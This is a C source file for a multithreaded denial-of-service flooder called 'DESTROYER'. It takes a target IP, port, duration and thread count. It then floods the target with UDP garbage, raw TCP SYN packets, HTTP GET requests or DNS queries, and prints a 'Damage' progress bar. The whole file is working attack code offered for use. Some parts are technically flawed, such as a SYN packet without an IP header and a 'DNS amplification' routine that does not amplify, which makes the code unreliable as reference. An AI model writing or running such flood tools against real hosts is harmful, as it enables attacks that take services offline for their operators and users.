// attack_binary.c – High performance, with progress bar and damage simulation
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <sys/socket.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <time.h>

#define PAYLOAD_GARBAGE 1
#define PAYLOAD_HTTP 2
#define PAYLOAD_DNS 3
#define PAYLOAD_SYN 4
#define PAYLOAD_ICMP 5

typedef struct {
    char ip[16];
    int port;
    int duration;
    int threads;
    int method;      // 1 UDP, 2 TCP, 3 HTTP, 4 DNS, 5 SYN
    int payload_type;
} attack_config_t;

volatile long long total_packets = 0;
volatile int running = 1;

// UDP flood (garbage)
void* udp_garbage(void* arg) {
    attack_config_t* cfg = (attack_config_t*)arg;
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    struct sockaddr_in addr;
    addr.sin_family = AF_INET;
    addr.sin_port = htons(cfg->port);
    inet_pton(AF_INET, cfg->ip, &addr.sin_addr);
    char packet[1024];
    memset(packet, 'X', 1024);
    time_t end = time(NULL) + cfg->duration;
    while (time(NULL) < end && running) {
        sendto(sock, packet, 1024, 0, (struct sockaddr*)&addr, sizeof(addr));
        __sync_fetch_and_add(&total_packets, 1);
    }
    close(sock);
    return NULL;
}

// TCP SYN flood (raw socket – requires root)
void* syn_flood(void* arg) {
    attack_config_t* cfg = (attack_config_t*)arg;
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_TCP);
    if (sock < 0) {
        perror("Raw socket not available, try with sudo");
        return NULL;
    }
    struct sockaddr_in addr;
    addr.sin_family = AF_INET;
    addr.sin_port = htons(cfg->port);
    inet_pton(AF_INET, cfg->ip, &addr.sin_addr);
    
    char packet[40]; // minimal TCP SYN
    struct tcphdr *tcp = (struct tcphdr*)packet;
    tcp->th_sport = htons(rand() % 65535);
    tcp->th_dport = htons(cfg->port);
    tcp->th_seq = rand();
    tcp->th_off = 5;
    tcp->th_flags = TH_SYN;
    tcp->th_win = htons(65535);
    
    time_t end = time(NULL) + cfg->duration;
    while (time(NULL) < end && running) {
        sendto(sock, packet, 40, 0, (struct sockaddr*)&addr, sizeof(addr));
        __sync_fetch_and_add(&total_packets, 1);
    }
    close(sock);
    return NULL;
}

// HTTP flood
void* http_flood(void* arg) {
    attack_config_t* cfg = (attack_config_t*)arg;
    char request[512];
    snprintf(request, sizeof(request),
        "GET / HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\nAccept: */*\r\nConnection: keep-alive\r\n\r\n", cfg->ip);
    time_t end = time(NULL) + cfg->duration;
    while (time(NULL) < end && running) {
        int sock = socket(AF_INET, SOCK_STREAM, 0);
        struct sockaddr_in addr;
        addr.sin_family = AF_INET;
        addr.sin_port = htons(cfg->port);
        inet_pton(AF_INET, cfg->ip, &addr.sin_addr);
        if (connect(sock, (struct sockaddr*)&addr, sizeof(addr)) == 0) {
            send(sock, request, strlen(request), 0);
            __sync_fetch_and_add(&total_packets, 1);
        }
        close(sock);
    }
    return NULL;
}

// DNS amplification
void* dns_flood(void* arg) {
    attack_config_t* cfg = (attack_config_t*)arg;
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    struct sockaddr_in addr;
    addr.sin_family = AF_INET;
    addr.sin_port = htons(cfg->port);
    inet_pton(AF_INET, cfg->ip, &addr.sin_addr);
    unsigned char dns_query[] = {
        0x12,0x34,0x01,0x00,0x00,0x01,0x00,0x00,0x00,0x00,0x00,0x00,
        0x03,'w','w','w',0x06,'g','o','o','g','l','e',0x03,'c','o','m',0x00,
        0x00,0x01,0x00,0x01
    };
    time_t end = time(NULL) + cfg->duration;
    while (time(NULL) < end && running) {
        sendto(sock, dns_query, sizeof(dns_query), 0, (struct sockaddr*)&addr, sizeof(addr));
        __sync_fetch_and_add(&total_packets, 1);
    }
    close(sock);
    return NULL;
}

int main(int argc, char* argv[]) {
    if (argc < 7) {
        printf("Usage: %s <IP> <PORT> <DURATION> <THREADS> <METHOD> <PAYLOAD>\n", argv[0]);
        printf("METHOD: 1=UDP, 2=TCP, 3=HTTP, 4=DNS, 5=SYN\n");
        return 1;
    }
    attack_config_t cfg;
    strcpy(cfg.ip, argv[1]);
    cfg.port = atoi(argv[2]);
    cfg.duration = atoi(argv[3]);
    cfg.threads = atoi(argv[4]);
    cfg.method = atoi(argv[5]);
    cfg.payload_type = atoi(argv[6]);

    printf("\n🔥 DESTROYER ATTACK IN PROGRESS 🔥\n");
    printf("🎯 Target: %s:%d\n", cfg.ip, cfg.port);
    printf("⏱️  Duration: %ds | 🧵 Threads: %d\n", cfg.duration, cfg.threads);
    printf("📦 Payload type: %d\n", cfg.payload_type);
    printf("========================================\n");

    pthread_t threads[cfg.threads];
    for (int i=0; i<cfg.threads; i++) {
        if (cfg.payload_type == PAYLOAD_GARBAGE)
            pthread_create(&threads[i], NULL, udp_garbage, &cfg);
        else if (cfg.payload_type == PAYLOAD_HTTP)
            pthread_create(&threads[i], NULL, http_flood, &cfg);
        else if (cfg.payload_type == PAYLOAD_DNS)
            pthread_create(&threads[i], NULL, dns_flood, &cfg);
        else if (cfg.payload_type == PAYLOAD_SYN)
            pthread_create(&threads[i], NULL, syn_flood, &cfg);
        else
            pthread_create(&threads[i], NULL, udp_garbage, &cfg);
    }

    // Real-time progress (like image: damage rate, time left)
    int last_percent = -1;
    for (int i=cfg.duration; i>0; i--) {
        int elapsed = cfg.duration - i;
        int percent = (elapsed * 100) / cfg.duration;
        if (percent != last_percent) {
            printf("\r⏰ Time left: %02d:%02d | 💥 Damage: %d%% | 📦 Packets: %lld", 
                   i/60, i%60, percent, total_packets);
            fflush(stdout);
            last_percent = percent;
        }
        sleep(1);
    }
    running = 0;
    printf("\n✅ Attack finished. Total packets: %lld\n", total_packets);
    return 0;
}